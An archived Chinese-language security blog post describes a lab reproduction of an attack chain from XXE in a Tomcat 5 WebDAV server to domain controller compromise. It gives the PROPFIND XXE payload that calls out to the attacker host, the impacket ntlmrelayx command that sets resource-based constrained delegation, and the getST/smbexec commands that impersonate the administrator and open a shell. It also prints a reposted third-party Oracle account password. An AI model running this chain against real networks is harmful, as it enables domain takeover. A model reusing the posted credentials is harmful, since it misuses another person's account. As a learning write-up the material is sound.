---
title: XXE到域控复现(基于资源的约束委派) | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/xxe-to-dc-replay
published_at: '2020-12-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: 概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。
license: 版权归原作者所有
content_hash: sha256:1c88990710124c147fe87b33dd6d30c6c299e6c25d92f507125c25dcd6218ce9
---

> **原文标题**：XXE到域控复现(基于资源的约束委派) | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/xxe-to-dc-replay>
> **发布日期**：2020-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# XXE到域控复现(基于资源的约束委派)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

Y4er2020年12月12日3 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[概述](#概述)[环境搭建](#环境搭建)[复现](#复现)[总结](#总结)

奇安信Ateam文章地址：[XXE to 域控](https://blog.ateam.qianxin.com/post/zhe-shi-yi-pian-bu-yi-yang-de-zhen-shi-shen-tou-ce-shi-an-li-fen-xi-wen-zhang/#4-xxe-to-%E5%9F%9F%E6%8E%A7)

## 概述

本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

一是对上文《Kerberos协议之基于资源的约束委派》的一个实战场景的讲解，二是加深对于资源约束委派的理解。

## 环境搭建

1. 域控DC 172.16.33.12
2. 目标机器DM2012 172.16.33.33
3. 攻击机Kali 172.16.33.99
4. 一个普通域账号 [jack@test.local](mailto:jack@test.local)
5. 其他机器 DM 172.16.33.8

webdav环境由jdk8u202和tomcat5.0.28

下载地址：

1. Tomcat5.0.28 <https://archive.apache.org/dist/tomcat/tomcat-5/v5.0.28/bin/jakarta-tomcat-5.0.28.zip>
2. JDK1.5 <https://www.oracle.com/java/technologies/javase/javase8-archive-downloads.html>
3. Oracle账号 [2696671285@qq.com](mailto:2696671285@qq.com) 密码：Oracle123 来自[老鼠拧刀满街找猫csdn](https://blog.csdn.net/LinBilin_/article/details/50217541)

tomcat5自带了webdav，将搭建在dm2012目标机器上。配置好JAVA_HOME的环境变量之后，通过`PsExec64.exe -i -s cmd`以system权限启动tomcat。

![image.png](./images/01.webp)

## 复现

通过OPTIONS请求探测支持的请求方式

![image.png](./images/02.webp)

通过PROPFIND方法触发XXE

![image.png](./images/03.webp)

```
PROPFIND /webdav/ HTTP/1.1
Host: 172.16.33.33:8080
Content-Length: 247

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE propertyupdate [
<!ENTITY loot SYSTEM "http://172.16.33.99/"> ]>
<D:propertyupdate xmlns:D="DAV:"><D:set><D:prop>
<a xmlns="http://172.16.33.99/">&loot;</a>
</D:prop></D:set></D:propertyupdate>
```

因为java`sun.net.www.protocol.http.HttpURLConnection`类在响应401时，会根据响应判断使用哪种认证模式，这个时候我们可以返回要求使用ntlm认证，这样拿到目标机器的ntlm hash(参见[Ghidra 从 XXE 到 RCE](https://xlab.tencent.com/cn/2019/03/18/ghidra-from-xxe-to-rce/))，继而通过中继其ntlm链接域控ldap添加基于资源的约束委派（我改我自己）。

而基于资源的约束委派还需要一个服务账户，我们可以通过Powermad来添加。而通过powermad添加就需要走Kerberos认证，即需要一个普通域账户Jack。

以域账户jack运行powermad添加机器账号，密码`test123`

![image.png](./images/04.png)

在域控上已经添加了该账户

![image.png](./images/05.webp)

此时我们需要通过ntlm中继实现`evilpc$`到`dm2012$`的传入信任关系，即设置`evilpc$`到`dm2012$`的资源约束委派。这个资源约束委派是在`dm2012$`上设置的，是我们通过ntlm中继`dm2012$`链接到域控的ldap设置的。

impacket启动ntlm中继

```
impacket-ntlmrelayx -t ldap://dc.test.local -debug -ip 172.16.33.99 --delegate-access --escalate-user evilpc\$
```

![image.png](./images/06.webp)

触发xxe之后中继成功修改委派。接着模拟administrator申请高权限票据，然后ptt就完事了。

```
python3 getST.py -dc-ip dc.test.local test/evilpc\$:test123 -spn cifs/dm2012.test.local -impersonate administrator
export KRB5CCNAME=administrator.ccache
python3 smbexec.py -no-pass -k dm2012.test.local
```

![image.png](./images/07.webp)

复现过程中碰到了`[-] Exception in HTTP request handler: invalid server address`的错误，解决办法是dns解析的问题，修改`/etc/resolv.conf`加上一行`nameserver 172.16.33.12`，让kali也能解析test.local域名就可以了。

## 总结

基于资源的约束委派利用条件：

1. 拥有一个任意的服务账户1或者计算机账户1(`evilpc$`)，如果没有，可以滥用普通域账户jack的MachineAccountQuota。
2. 获得服务账户2的LDAP权限，文中采用的ntlm中继
3. 配置服务1对服务2的约束委派
4. 发起S4U2Proxy申请高权限票据进行ptt

相比于传统约束委派，信任关系的传入传出方向不同，设置的对象不同。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos Bronze Bit Attack 绕过约束委派限制**](/posts/kerberos-bronze-bit-attack/)

[下一篇 →**Kerberos协议之基于资源的约束委派**](/posts/kerberos-resource-based-constrained-delegation/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日2 分钟阅读

## [Kerberos协议之约束委派](/posts/kerberos-constrained-delegation/)

概述 因为非约束委派的不安全性，约束委派应运而生。在2003之后微软引入了非约束委派，对Kerberos引入S4U，包含了两个子协议S4U2self、S4U2proxy。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-constrained-delegation/)
